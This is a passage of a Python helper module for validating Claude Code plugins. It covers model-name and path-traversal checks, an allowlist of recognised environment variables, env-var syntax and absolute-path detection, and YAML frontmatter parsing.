_SHORT_MODEL_RE = re.compile(r"^(?:haiku|sonnet|opus|fable|inherit|default|opusplan|best)(?:\[1m\])?$", re.IGNORECASE)


def is_valid_model(value: str) -> bool:
    """Check if a model value is valid (short name, alias, or full model ID).

    Valid formats:
    - Short aliases: haiku, sonnet, opus, fable, inherit, default, opusplan
    - With 1M context: opus[1m], sonnet[1m], claude-opus-4-6[1m]
    - Full model IDs: claude-opus-4-6, claude-sonnet-4-5-20251001
    """
    return bool(_SHORT_MODEL_RE.match(value)) or bool(_FULL_MODEL_ID_RE.match(value))


def path_has_traversal(path: object) -> bool:
    """Return True when ``path`` contains a `..` path SEGMENT.

    Segment-aware on purpose: a directory named ``..tools`` is a valid name
    (CC v2.1.265/.268 fixed the loader and ``claude plugin validate`` to accept
    it), so a substring test ``".." in path`` is a false positive. Splits on
    both ``/`` and ``\\`` so Windows-style traversal (``a\\..\\b``) is caught.
    Accepts ``object`` because callers pass untrusted JSON values; a non-str
    is "no traversal". Shared so validate_plugin and validate_marketplace use
    one rule instead of two copies that can drift.
    """
    if not isinstance(path, str):
        return False
    return any(p == ".." for p in re.split(r"[\\/]+", path))


# Environment variables provided by Claude Code at plugin load time.
# Plugins must use these instead of hardcoded absolute paths.
# Also includes Claude Code-configuration env vars that plugin authors may
# legitimately document or reference (OTEL_* for telemetry, CRON flags, etc.)
# — flagging them as unknown would produce false positives on legitimate plugin
# documentation. See env-vars.md + monitoring-usage.md + scheduled-tasks.md.
VALID_PLUGIN_ENV_VARS = {
    # Plugin-scoped (set by Claude Code per plugin/hook/skill)
    "CLAUDE_PLUGIN_ROOT",  # Plugin's root directory (all plugin hooks)
    "CLAUDE_PLUGIN_DATA",  # Persistent data directory that survives updates (v2.1.78)
    "CLAUDE_PROJECT_DIR",  # Project root directory (all hooks)
    "CLAUDE_ENV_FILE",  # SessionStart/CwdChanged/FileChanged — write export statements to persist env vars
    "CLAUDE_CODE_REMOTE",  # Set to "true" in remote web environments; not set in local CLI
    "CLAUDE_CODE_REMOTE_SESSION_ID",  # v2.1.x — cloud-session ID for transcript links (env-vars.md L123)
    "CLAUDE_CODE_MCP_SERVER_NAME",  # v2.1.85 — MCP server name, available in headersHelper scripts
    "CLAUDE_CODE_MCP_SERVER_URL",  # v2.1.85 — MCP server URL, available in headersHelper scripts
    "CLAUDE_CODE_TEAM_NAME",  # v2.1.x — agent team name for team members (env-vars.md L142)
    "CLAUDE_CODE_TASK_LIST_ID",  # v2.1.x — shared task list across sessions (env-vars.md L141)
    "CLAUDE_SKILL_DIR",  # Skill's own directory — for skills to reference their own files in SKILL.md
    "CLAUDE_SESSION_ID",  # Current session ID (skills.md — string substitution)
    "CLAUDECODE",  # Set to "1" in shells spawned by Claude Code (env-vars.md)
    # Telemetry / monitoring (monitoring-usage.md)
    "TRACEPARENT",  # W3C trace context propagated to Bash/PowerShell subprocesses when tracing active
    "TRACESTATE",  # v2.1.110 — companion trace-context header for SDK/headless distributed tracing
    "CLAUDE_CODE_ENABLE_TELEMETRY",  # Opt-in flag for OTEL export
    "CLAUDE_CODE_ENHANCED_TELEMETRY_BETA",  # Opt-in flag for enhanced OTEL (beta)
    "CLAUDE_CODE_OTEL_HEADERS_HELPER_DEBOUNCE_MS",  # Interval (default 1740000 = 29 min)
    "CLAUDE_CODE_MAX_RETRIES",  # Default 10 — referenced by telemetry retry-exhaustion detection
    # Scheduled tasks (scheduled-tasks.md)
    "CLAUDE_CODE_DISABLE_CRON",  # Disable the scheduler entirely
    # Feature flags (costs.md, features-overview.md)
    "CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS",  # User-level opt-in for agent teams (not plugin-shipped)
    "CLAUDE_CODE_USE_POWERSHELL_TOOL",  # Windows/macOS/Linux PowerShell opt-in (v2.1.84/v2.1.111)
    "MAX_THINKING_TOKENS",  # Extended-thinking token budget cap (default 8000)
    # Full OTEL env-var surface (monitoring-usage.md) — recognized to avoid
    # "unknown env var" false positives on legitimate enterprise telemetry setup.
    # Plugin-shipped settings SHOULD NOT include these (admin-managed), but
    # plugin READMEs and docs commonly reference them.
    "OTEL_METRICS_EXPORTER",
    "OTEL_LOGS_EXPORTER",
    "OTEL_TRACES_EXPORTER",
    "OTEL_EXPORTER_OTLP_PROTOCOL",
    "OTEL_EXPORTER_OTLP_ENDPOINT",
    "OTEL_EXPORTER_OTLP_HEADERS",
    "OTEL_EXPORTER_OTLP_METRICS_PROTOCOL",
    "OTEL_EXPORTER_OTLP_METRICS_ENDPOINT",
    "OTEL_EXPORTER_OTLP_LOGS_PROTOCOL",
    "OTEL_EXPORTER_OTLP_LOGS_ENDPOINT",
    "OTEL_EXPORTER_OTLP_TRACES_PROTOCOL",
    "OTEL_EXPORTER_OTLP_TRACES_ENDPOINT",
    "OTEL_EXPORTER_OTLP_METRICS_CLIENT_KEY",
    "OTEL_EXPORTER_OTLP_METRICS_CLIENT_CERTIFICATE",
    "OTEL_METRIC_EXPORT_INTERVAL",
    "OTEL_LOGS_EXPORT_INTERVAL",
    "OTEL_TRACES_EXPORT_INTERVAL",
    "OTEL_LOG_USER_PROMPTS",  # Privacy-sensitive — flagged as CRITICAL when plugin-shipped
    "OTEL_LOG_TOOL_DETAILS",
    "OTEL_LOG_TOOL_CONTENT",
    "OTEL_LOG_RAW_API_BODIES",  # Privacy-sensitive — flagged as CRITICAL when plugin-shipped
    "OTEL_METRICS_INCLUDE_SESSION_ID",
    "OTEL_METRICS_INCLUDE_VERSION",
    "OTEL_METRICS_INCLUDE_ACCOUNT_UUID",
    "OTEL_EXPORTER_OTLP_METRICS_TEMPORALITY_PREFERENCE",
    "OTEL_RESOURCE_ATTRIBUTES",
    # v2.1.214 — OTel SDK attribute-value length limits CC honors (env-vars.md);
    # CC caps content attributes at the smallest of these and CLAUDE_CODE_OTEL_CONTENT_MAX_LENGTH.
    "OTEL_ATTRIBUTE_VALUE_LENGTH_LIMIT",
    "OTEL_LOGRECORD_ATTRIBUTE_VALUE_LENGTH_LIMIT",
    "OTEL_SPAN_ATTRIBUTE_VALUE_LENGTH_LIMIT",
    # v2.22.2 batch: ANTHROPIC_* core API vars referenced pervasively in plugin
    # docs, env blocks, and settings.json env maps. False-positive source if absent.
    "ANTHROPIC_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "ANTHROPIC_BASE_URL",
    "ANTHROPIC_BEDROCK_BASE_URL",
    "ANTHROPIC_BEDROCK_REGION_PREFIX",  # v2.1.222 — Bedrock inference-profile region prefix
    "ANTHROPIC_BEDROCK_SERVICE_TIER",  # v2.1.122 — Bedrock service tier (default/flex/priority)
    "ANTHROPIC_BETAS",  # v2.1.98 — beta opt-ins as env var
    "ANTHROPIC_CUSTOM_HEADERS",
    "ANTHROPIC_VERTEX_BASE_URL",
    "ANTHROPIC_VERTEX_PROJECT_ID",
    "ANTHROPIC_VERTEX_REGION",
    # Anthropic model-override env vars (v2.0.17 / v2.1.78 / v2.1.84)
    "ANTHROPIC_DEFAULT_OPUS_MODEL",
    "ANTHROPIC_DEFAULT_SONNET_MODEL",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL",
    "ANTHROPIC_DEFAULT_OPUS_MODEL_NAME",
    "ANTHROPIC_DEFAULT_OPUS_MODEL_DESCRIPTION",
    "ANTHROPIC_DEFAULT_SONNET_MODEL_NAME",
    "ANTHROPIC_DEFAULT_SONNET_MODEL_DESCRIPTION",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL_NAME",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL_DESCRIPTION",
    "ANTHROPIC_DEFAULT_OPUS_MODEL_SUPPORTS",
    "ANTHROPIC_DEFAULT_SONNET_MODEL_SUPPORTS",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL_SUPPORTS",
    "ANTHROPIC_CUSTOM_MODEL_OPTION",
    "ANTHROPIC_CUSTOM_MODEL_OPTION_NAME",
    "ANTHROPIC_CUSTOM_MODEL_OPTION_DESCRIPTION",
    # Plugin-lifecycle CLAUDE_CODE_PLUGIN_* env vars (v2.1.51 / v2.1.72 /
    # v2.1.78 / v2.1.90). Plugin authors legitimately reference these in docs,
    # CI, and setup scripts — false-positive source if absent.
    "CLAUDE_CODE_PLUGIN_SEED_DIR",
    "CLAUDE_CODE_PLUGIN_KEEP_MARKETPLACE_ON_FAILURE",
    "CLAUDE_CODE_PLUGIN_CACHE_DIR",
    "CLAUDE_CODE_PLUGIN_GIT_TIMEOUT_MS",
    # CLAUDE_CODE_* feature flags / toggles referenced in plugin docs + env blocks
    "CLAUDE_CODE_SIMPLE",  # v2.1.50 — set by --bare flag
    "CLAUDE_CODE_SUBPROCESS_ENV_SCRUB",  # v2.1.83 — security-critical
    "CLAUDE_CODE_DISABLE_BACKGROUND_TASKS",  # v2.1.4
    "CLAUDE_CODE_TMPDIR",  # v2.1.5
    "CLAUDE_CODE_DISABLE_GIT_INSTRUCTIONS",  # v2.1.69
    "CLAUDE_CODE_ADDITIONAL_DIRECTORIES_CLAUDE_MD",  # v2.1.20
    "CLAUDE_CODE_DISABLE_1M_CONTEXT",  # v2.1.50
    "CLAUDE_CODE_DISABLE_NONSTREAMING_FALLBACK",  # v2.1.82
    "CLAUDE_CODE_SESSIONEND_HOOKS_TIMEOUT_MS",  # v2.1.74
    "CLAUDE_CODE_PERFORCE_MODE",  # v2.1.98
    "CLAUDE_CODE_SCRIPT_CAPS",  # v2.1.98
    "CLAUDE_CODE_USE_MANTLE",  # v2.1.94 — Bedrock Mantle
    "CLAUDE_CODE_CERT_STORE",  # v2.1.101 — "bundled" to force bundled CAs
    "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC",  # v2.0.17
    "CLAUDE_CODE_DISABLE_TERMINAL_TITLE",  # v2.1.79
    # v2.1.223 — allow a model id whose context window Claude Code does not know
    "CLAUDE_CODE_DISABLE_UNKNOWN_MODEL_WINDOW_ENFORCEMENT",
    "CLAUDE_CODE_USER_DIALOG_TIMEOUT_MS",  # v2.1.224 (env-vars.md) — overrides the `dialogExpiry` setting
    "CLAUDE_CODE_EXIT_AFTER_STOP_DELAY",  # v2.0.35
    "CLAUDE_CODE_ENABLE_AWAY_SUMMARY",  # v2.1.108
    "CLAUDE_CODE_ENABLE_TASKS",  # v2.1.19
    "CLAUDE_CODE_MAX_CONTEXT_TOKENS",  # v2.1.98
    "CLAUDE_CODE_MAX_OUTPUT_TOKENS",  # v2.1.69
    "CLAUDE_CODE_FILE_READ_MAX_OUTPUT_TOKENS",  # v2.1.0
    "CLAUDE_CODE_ACCOUNT_UUID",  # v2.1.51 — internal, read-only
    "CLAUDE_CODE_USER_EMAIL",  # v2.1.51 — internal, read-only
    "CLAUDE_CODE_ORGANIZATION_UUID",  # v2.1.51 — internal, read-only
    "CLAUDE_CODE_SHELL",  # v2.0.65 — override shell used for Bash tool
    "CLAUDE_CODE_DEBUG_LOGS_DIR",  # cli-reference.md --debug-file
    "CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS",  # v2.1.25 / v2.1.81
    "CLAUDE_CODE_GIT_BASH_PATH",  # v2.1.98 — Windows git-bash path override
    "CLAUDE_CODE_PROXY_RESOLVES_HOSTS",  # v2.0.55
    "CLAUDE_CODE_SKIP_BEDROCK_AUTH",  # v2.1.96
    "CLAUDE_REMOTE_CONTROL_SESSION_NAME_PREFIX",  # v2.1.84
    "CLAUDE_STREAM_IDLE_TIMEOUT_MS",  # v2.1.84
    "CLAUDE_BASH_NO_LOGIN",  # v1.0.124 — preserved reference
    "CLAUDE_CONFIG_DIR",  # env-vars.md — override ~/.claude
    # MCP-specific env vars (plugin authors reference these in docs)
    "MCP_CONNECTION_NONBLOCKING",  # v2.1.89
    "ENABLE_CLAUDEAI_MCP_SERVERS",  # v2.1.63
    "ENABLE_TOOL_SEARCH",  # v2.1.72
    # AWS / Bedrock auth env vars
    "AWS_BEARER_TOKEN_BEDROCK",  # v2.1.94
    # Auto-updater + feature toggles referenced in plugin READMEs
    "DISABLE_AUTOUPDATER",  # discover-plugins.md
    "FORCE_AUTOUPDATE_PLUGINS",  # discover-plugins.md
    "DISABLE_TELEMETRY",  # v2.1.98
    "DISABLE_COMPACT",  # v2.1.98
    "DISABLE_PROMPT_CACHING",  # v2.1.98
    "DISABLE_PROMPT_CACHING_1H",
    "DISABLE_PROMPT_CACHING_5M",
    "ENABLE_PROMPT_CACHING_1H",  # v2.1.108
    "ENABLE_PROMPT_CACHING_1H_BEDROCK",
    "FORCE_PROMPT_CACHING_5M",
    "FORCE_HYPERLINK",  # v2.1.94
    # OAuth / auth token vars
    "CLAUDE_CODE_OAUTH_TOKEN",  # env-vars.md
    "CLAUDE_CODE_OAUTH_REFRESH_TOKEN",
    "CLAUDE_CODE_OAUTH_SCOPES",
    # Standard Node/proxy/network vars plugins may legitimately document
    "NODE_EXTRA_CA_CERTS",  # v2.1.73
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "NO_PROXY",
    # Demo / dev-only
    "IS_DEMO",  # v2.1.0
    # Phase 13 (v2.1.121) — beta-tracing + telemetry-helper additions
    "ENABLE_BETA_TRACING_DETAILED",
    "BETA_TRACING_ENDPOINT",
    "ENABLE_ENHANCED_TELEMETRY_BETA",  # alias for CLAUDE_CODE_ENHANCED_TELEMETRY_BETA
    # Skill content / hook-output substitutions (env-vars.md / skills.md v2.1.121)
    "CLAUDE_EFFORT",  # v2.1.120 — current effort level (skills/hook substitution)
    # Channel plugins (channels.md v2.1.121) — common token names
    "TELEGRAM_BOT_TOKEN",
    "DISCORD_BOT_TOKEN",
    # Bash tool behaviour (tools-reference.md v2.1.121)
    "CLAUDE_BASH_MAINTAIN_PROJECT_WORKING_DIR",
    # Settings/UI flags referenced in plugin docs
    "CLAUDE_CODE_HIDE_CWD",  # v2.1.119 — hides cwd in startup logo
    "DISABLE_UPDATES",  # v2.1.118 — strict superset of DISABLE_AUTOUPDATER
    "AI_AGENT",  # v2.1.120 — set by CC for subprocess attribution
    "CLAUDE_CODE_FORK_SUBAGENT",  # v2.1.117 — opt-in for forked subagents on external builds
    "CLAUDE_CODE_PROVIDER_MANAGED_BY_HOST",  # v2.1.126 — host-managed deployment marker (Bedrock/Vertex/Foundry)
    "CLAUDE_CODE_ENABLE_GATEWAY_MODEL_DISCOVERY",  # v2.1.129 — opt-in for /v1/models gateway discovery
    "CLAUDE_CODE_FORCE_SYNC_OUTPUT",  # v2.1.129 — force-enable synchronized output for terminals auto-detection misses
    "CLAUDE_CODE_PACKAGE_MANAGER_AUTO_UPDATE",  # v2.1.129 — opt-in homebrew/winget background auto-update
    "CLAUDE_CODE_SESSION_ID",  # v2.1.132 — Bash subprocess session id (matches `session_id` passed to hooks)
    "CLAUDE_CODE_CHILD_SESSION",  # v2.1.172 — set in CC-spawned subprocesses (distinct from a stdio MCP server)
    "CLAUDE_CODE_DISABLE_ALTERNATE_SCREEN",  # v2.1.132 — opt out of fullscreen alternate-screen renderer
    "CLAUDE_CODE_EFFORT_LEVEL",  # v2.1.132 — overrides the /effort picker default
    "CLAUDE_CODE_ENABLE_FEEDBACK_SURVEY_FOR_OTEL",  # v2.1.136 — re-enable session-quality survey for enterprises capturing OTEL responses
    "CLAUDE_CODE_PLUGIN_PREFER_HTTPS",  # v2.1.141 — clone GitHub plugin sources over HTTPS instead of SSH (no-SSH environments)
    "CLAUDE_CODE_OPUS_4_6_FAST_MODE_OVERRIDE",  # v2.1.142 — set to "1" to pin fast mode to Opus 4.6 (default since v2.1.142 is Opus 4.7)
    "CLAUDE_CODE_POWERSHELL_RESPECT_EXECUTION_POLICY",  # v2.1.143 — set to "1" to opt out of PowerShell's -ExecutionPolicy Bypass default
    "CLAUDE_CODE_STOP_HOOK_BLOCK_CAP",  # v2.1.143 — override the default cap of 8 consecutive hook blocks before turn ends with warning
    "CLAUDE_CODE_WORKFLOWS",  # v2.1.147 — set to "1" to enable the Workflow tool (off by default)
    "CLAUDE_CODE_PROCESS_WRAPPER",  # v2.1.208 — corporate-launcher argv prefix for CC-spawned background processes (settings twin processWrapper v2.1.210)
    "CLAUDE_AX_SCREEN_READER",  # v2.1.181 — "1"/"0" to force screen-reader-friendly output (settings twin axScreenReader)
    "CLAUDE_CODE_FORWARD_SUBAGENT_TEXT",  # v2.1.211 — "1" to emit subagent text/thinking in stream-json (--forward-subagent-text)
    "CLAUDE_CODE_MAX_WEB_SEARCHES_PER_SESSION",  # v2.1.212 — cap on WebSearch calls per session (default 200)
    "CLAUDE_CODE_MAX_SUBAGENTS_PER_SESSION",  # v2.1.212 — cap on Agent-tool subagent spawns per session (default 200)
    "CLAUDE_CODE_MCP_AUTO_BACKGROUND_MS",  # v2.1.212 — ms before a long MCP tool call auto-backgrounds (default 120000; 0 disables)
    "CLAUDE_CODE_OTEL_CONTENT_MAX_LENGTH",  # v2.1.214 — max length of content-bearing OTEL attributes (default 61440 = 60 KB)
    "CLAUDE_CODE_MAX_CONCURRENT_SUBAGENTS",  # v2.1.217 — cap on concurrently-running subagents (default 20)
    "CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH",  # v2.1.217 — allow subagents to spawn nested subagents (default: no nesting)
    # Anthropic *_SUPPORTED_CAPABILITIES — spec-correct suffix
    "ANTHROPIC_DEFAULT_OPUS_MODEL_SUPPORTED_CAPABILITIES",
    "ANTHROPIC_DEFAULT_SONNET_MODEL_SUPPORTED_CAPABILITIES",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL_SUPPORTED_CAPABILITIES",
    "ANTHROPIC_CUSTOM_MODEL_OPTION_SUPPORTED_CAPABILITIES",
    "ANTHROPIC_WORKSPACE_ID",  # v2.1.141 — workload identity federation, scopes the minted token to a specific workspace when the federation rule covers more than one
    # CC spec sync v2.1.248 (env-vars.md)
    "CLAUDE_CODE_RESTRICTED",  # v2.1.248 — same as --restricted; strips run/code tools + WebFetch, refuses bypassPermissions, ignores settings files
    # CC spec sync v2.1.260 (sub-agents.md "Choose a model" / "Run every subagent on one model")
    "CLAUDE_CODE_SUBAGENT_MODEL",  # default model for subagents/team members/workflow agents not otherwise assigned one
    "CLAUDE_CODE_SUBAGENT_MODEL_FORCE",  # v2.1.257 — set to "1" to force CLAUDE_CODE_SUBAGENT_MODEL onto every subagent, ignoring per-invocation/definition model overrides
    # CC spec sync v2.1.258–281. This set is a CURATED plugin-authoring allowlist,
    # not an env-vars.md catalog (v5.8.0/v5.11.0 ruling): only vars a plugin
    # plausibly references are added. Skipped on purpose — host/gateway/runtime
    # toggles no plugin sets: CLAUDE_CODE_AUTO_MODE_SERVER, CLAUDE_CODE_GATEWAY_HINT_HEADERS,
    # CLAUDE_CODE_BG_TASKS_REPORT_RUNNING, CLAUDE_CODE_GATEWAY_MODEL_DISCOVERY_TIMEOUT_MS,
    # CLAUDE_CODE_SKIP_FAST_MODE_ORG_CHECK, CLAUDE_CODE_DISABLE_SUBSTITUTION_RM_PROMPT,
    # CLAUDE_CODE_DISABLE_DANGEROUS_RM_TIMEOUT, and the OTEL_* additions.
    # NOTE (v2.1.284 sync): the two *_RM_* toggles named above as skipped were
    # added below when the v2.1.284 window documented them in env-vars.md —
    # a documented var a plugin references should not draw "unknown variable".
    "CLAUDE_CODE_MAX_MCP_DESCRIPTION_LENGTH",  # v2.1.280 — cap on MCP tool descriptions / server instructions (default 2048)
    "CLAUDE_CODE_MCP_STARTUP_WAIT_MS",  # v2.1.274 — how long the first non-interactive turn waits for MCP servers (0 = don't wait)
    "CLAUDE_CODE_WEBFETCH_DEADLINE_MS",  # v2.1.268 — WebFetch deadline (default 300000; 0 turns it off)
    "CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS",  # v2.1.269 — per-run concurrent agent limit for the Workflow tool (1–256)
    # CC spec sync v2.1.284 (env-vars.md, in-window only). The 233 pre-existing
    # doc vars missing from this set are TRDD-D9ISDLOZ — NOT bulk-added blind.
    "CLAUDE_CODE_PLUGIN_DIRS",  # v2.1.280 — additional plugin directories to load
    "CLAUDE_CODE_PLUGIN_DIR_WATCH",  # gap report B6 — documented env var (mods-reference "Settings and environment variables"); sibling of CLAUDE_CODE_PLUGIN_DIRS
    "CLAUDE_CODE_DISABLE_DANGEROUS_RM_TIMEOUT",  # v2.1.281 — disables the rm command timeout guard
    "CLAUDE_CODE_DISABLE_SUBSTITUTION_RM_PROMPT",  # v2.1.281 — suppresses the substitution rm confirmation prompt
    "CLAUDE_CODE_DISABLE_POWERSHELL_CMD_RM_DENY",  # v2.1.283 — opt out of the PowerShell cmd rm deny rule
    "CLAUDE_CODE_DISABLE_WEB_FETCH",  # v2.1.287 — documented var a plugin may reference (decision (j), TRDD-TLCJ9LPE)
    "VERTEX_REGION_CLAUDE_5_5_SONNET",  # v2.1.284 — Vertex region override for Sonnet 5.5
    "VERTEX_REGION_CLAUDE_5_5_OPUS",  # v2.1.280 (sync miss) — Vertex region override for Opus 5.5
}

# Env var name pattern matching for dynamic plugin env vars.
# - CLAUDE_PLUGIN_OPTION_<KEY> — exported for each userConfig key in plugin.json (v2.1.98)
# - user_config.<KEY> — GAP-57: plugins-reference.md L433 documents the
#   ``${user_config.KEY}`` substitution token (the same userConfig values,
#   referenced by dotted name inside hook/MCP commands). Recognizing this
#   prevents the skill/command substitution linter from flagging legitimate
#   ``${user_config.foo}`` references as unknown variables.
PLUGIN_ENV_VAR_PATTERNS = (
    re.compile(r"^CLAUDE_PLUGIN_OPTION_[A-Z][A-Z0-9_]*$"),
    re.compile(r"^user_config\.[a-zA-Z_][a-zA-Z0-9_]*$"),
)


# ---------------------------------------------------------------------------
# The dependency-resolution tag `{name}--v{version}` — ONE predicate, TWO callers
# ---------------------------------------------------------------------------
# `validate_plugin` (the RC-DEP-TAG-PIPELINE warning) and `standardize_plugin`
# (the #165 migration) must agree EXACTLY on "does this publish.py already mint
# the tag?". They used to carry two hand-synced copies with a comment begging the
# next author to mirror any change. This is that single definition instead: a
# disagreement here would let the migration "fix" a file the validator still
# flags, or skip one it does not.
#
# WHY THE SHAPE, NOT THE NAME (issue #168): the previous predicate was
#
#     "--v" in body and ("dependency_tag" in body or "dep_tag" in body)
#
# and it was wrong twice over. The `"--v" in body` half is decorative — EVERY
# publish.py contains `--verbose` / `--version` / `--verify`, so it is true
# always. That left the VARIABLE NAME as the entire discriminator: a plugin that
# builds the tag correctly from the manifest but calls it `resolver_tag` was
# reported as never emitting the tag it demonstrably ships (and its releases were
# resolvable all along). That inverts the incentive — hard-code the plugin name
# and you pass; derive it from the manifest, which is what we tell people to do,
# and you get flagged.
#
# So key on the CONSTRUCTION SHAPE: the `--v` separator immediately followed by a
# format/concat token — `{` (f-string), `"`/`'` (string concat), `%` (%-format),
# `+`. A CLI flag cannot produce that: `--verbose` is followed by a letter. This
# is what "the tag is being BUILT here" looks like regardless of what the author
# named the variable.
DEP_TAG_CONSTRUCT_RE = re.compile(r"""--v(?=[{"'%]|\s*\+)""")


def publish_py_creates_dependency_tag(text: str) -> bool:
    """True when this ``publish.py`` builds a ``{name}--v{version}`` tag at all.

    Name-agnostic by construction (see the module comment above). Matches the
    real shapes found in the wild::

        f"{name}--v{new_ver}"          # f-string        → `--v{`
        name + "--v" + version         # concat          → `--v"`
        "%s--v%s" % (name, version)    # %-format        → `--v%`

    and never matches ``--verbose`` / ``--version`` / ``--verify``.
    """
    return bool(DEP_TAG_CONSTRUCT_RE.search(text))


def is_valid_plugin_env_var(name: str) -> bool:
    """Check if an env var name is a recognized plugin env var (exact or pattern match)."""
    if name in VALID_PLUGIN_ENV_VARS:
        return True
    return any(p.match(name) for p in PLUGIN_ENV_VAR_PATTERNS)


# =============================================================================
# Shared env-var + absolute-path helpers (single source of truth for MCP/LSP)
# =============================================================================
#
# validate_mcp.py and validate_lsp.py historically kept byte-for-byte copies of
# ENV_VAR_PATTERN / is_absolute_path / validate_env_var_syntax. The copies
# drifted (the MCP is_absolute_path once missed `~/`, `C:/` and UNC paths that
# the LSP one caught — audit DRY-DRIFT #3 / MCP-ABS-ASYM #1). They now import
# these definitions, so the two can never disagree again. NOTE: validate_path_value
# is deliberately NOT hoisted — the MCP and LSP variants differ on purpose (MCP
# adds a relative-path "should use ${CLAUDE_PLUGIN_ROOT}" MINOR and gates the
# existence check on a file extension; LSP checks existence for extensionless
# binaries too and emits a different message), so unifying them would change
# behavior.

# Environment variable pattern: ${VAR} or ${VAR:-default}.
ENV_VAR_PATTERN = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)(?::-([^}]*))?\}")


def is_absolute_path(path: str) -> bool:
    """Check if a path appears to be an absolute path (without env var substitution).

    Detects POSIX absolute paths ("/foo"), Windows drive-letter paths using
    either separator ("C:\\foo" or "C:/foo"), Windows UNC paths ("\\\\server\\share"
    or "//server/share"), and tilde-expansion paths ("~/foo"). Paths starting
    with a "${VAR}" env-var reference are never considered absolute because
    their absoluteness depends on expansion context.

    Detection runs on any platform (not just the host OS) because plugin
    configs may be authored on Windows and shipped cross-platform.
    """
    if path.startswith("${"):
        return False
    if path.startswith(("/", "\\", "~")):
        return True
    # Windows drive-letter paths: "C:\foo" or "C:/foo".
    if len(path) >= 3 and path[1] == ":" and path[2] in ("\\", "/") and path[0].isalpha():
        return True
    return False


def validate_env_var_syntax(value: str, report: ValidationReport, context: str) -> None:
    """Validate environment variable syntax in a string value.

    A raw `${`-vs-`}` count comparison produced a false MAJOR on valid input
    like "${VAR:-x}extra}" (one `${`, two `}`) — audit MCP-BRACE-FP #15.
    Instead, flag a `${` ONLY when no valid env-var reference begins at that
    position: that still catches the genuine failures (unclosed `${VAR`, empty
    `${}`, invalid name `${1BAD}`) without false-flagging a valid ref trailed
    by a literal brace. INFO is emitted for required (no-default) env vars that
    are not recognized plugin vars.
    """
    if "${" in value:
        valid_starts = {m.start() for m in ENV_VAR_PATTERN.finditer(value)}
        search_idx = value.find("${")
        while search_idx != -1:
            if search_idx not in valid_starts:
                report.major(f"Malformed env var syntax (unclosed braces) in {context}")
                return
            search_idx = value.find("${", search_idx + 2)

        for match in ENV_VAR_PATTERN.finditer(value):
            var_name = match.group(1)
            default = match.group(2)
            if default is None and not is_valid_plugin_env_var(var_name):
                report.info(f"Env var ${{{var_name}}} has no default value in {context} - config will fail if not set")


# =============================================================================
# Shared frontmatter parsing + description threshold (single source of truth)
# =============================================================================
#
# validate_skill.py, validate_skill_comprehensive.py and validate_command.py
# each carried a byte-for-byte copy of parse_frontmatter and the literal `10`
# "very short description" threshold. The copies were kept in sync by hand and
# had already drifted once (a missing BOM strip; audit m6). Centralising them
# here makes drift impossible.

# Minimum description length below which a skill/command description is flagged
# "very short" (one MINOR). Shared so the three validators agree.
MIN_DESCRIPTION_CHARS = 10


def parse_frontmatter(
    content: str,
    *,
    yaml_loader: Callable[[str], Any] | None = None,
    yaml_error: type[BaseException] | tuple[type[BaseException], ...] | None = None,
) -> tuple[dict[str, Any] | None, str, int]:
    """Parse YAML frontmatter from a skill/command file.

    Returns ``(frontmatter_dict, body_content, frontmatter_end_line)`` and
    ``(None, content, 0)`` when there is no parseable frontmatter.

    ``yaml_loader`` / ``yaml_error`` are optional so callers can inject their
    own backend: validate_skill.py passes its pyyaml-or-``_minimal_yaml``
    fallback (issue #14) so the script stays importable without pyyaml. When
    omitted, pyyaml is imported lazily (matching what validate_command.py and
    validate_skill_comprehensive.py did inline). They MUST be supplied together
    or both omitted.

    A leading UTF-8 BOM (U+FEFF) is stripped before the delimiter check: a BOM
    is valid UTF-8 (encoding validation passes) but it prefixes the opening
    ``---``, so without stripping it a BOM-prefixed file (common from Windows
    editors) would be silently treated as having NO frontmatter (audit m6).

    The closing delimiter is matched as a ``---`` LINE, never a bare ``---``
    substring: ``content.split("---", 2)`` corrupts valid frontmatter whose
    VALUE contains ``---`` (e.g. ``description: "use --- as a separator"``).

    The closing ``---`` is recognized only when it sits at column 0 (no leading
    whitespace), matching YAML's directives-end marker rule: an INDENTED ``---``
    is block-scalar content, not a document delimiter. Without this, a literal
    (``|``)/folded (``>``) block scalar whose body contains a ``---`` line would
    truncate the value and silently drop every field after it into ``body``
    (audit b07): e.g. ``description: |`` with ``  ---`` in its body lost both the
    rest of the description AND a trailing ``allowed-tools:`` field.
    """
    if (yaml_loader is None) != (yaml_error is None):
        raise ValueError("parse_frontmatter: pass yaml_loader and yaml_error together, or neither")
    if yaml_loader is None or yaml_error is None:
        import yaml

        yaml_loader = yaml.safe_load
        yaml_error = yaml.YAMLError

    content = content.lstrip("﻿")
    if not content.startswith("---"):
        return None, content, 0

    lines = content.split("\n")
    if lines[0].strip() != "---":
        return None, content, 0
    closing_idx = None
    for idx in range(1, len(lines)):
        # Only a column-0 ``---`` is a closing delimiter. ``rstrip()`` (not
        # ``strip()``) tolerates trailing whitespace from editors but rejects a
        # LEADING-indented ``---``, which is block-scalar content — never a YAML
        # document marker (audit b07).
        if lines[idx].rstrip() == "---":
            closing_idx = idx
            break
    if closing_idx is None:
        return None, content, 0

    fm_text = "\n".join(lines[1:closing_idx])
    body = "\n".join(lines[closing_idx + 1 :])
    try:
        frontmatter = yaml_loader(fm_text)
        if frontmatter is None:
            frontmatter = {}
        fm_end_line = closing_idx + 1
        return frontmatter, body, fm_end_line
    except yaml_error:
        return None, content, 0


# =============================================================================
# Duplicate top-level frontmatter keys (raw, pre-YAML scan)
# =============================================================================
#
# ``yaml.safe_load`` accepts a DUPLICATED mapping key silently and keeps the
# LAST occurrence. An agent that declares ``tools:`` twice therefore validates
# clean while the author's first grant is discarded at load time — the parsed
# dict cannot reveal the loss, because the duplicate is already gone by the
# time the validator sees it. The only place the evidence survives is the RAW
# frontmatter text, so this check runs BEFORE the YAML load.
#
# FP-proofing: only a key at COLUMN 0 counts. Every nested mapping key and
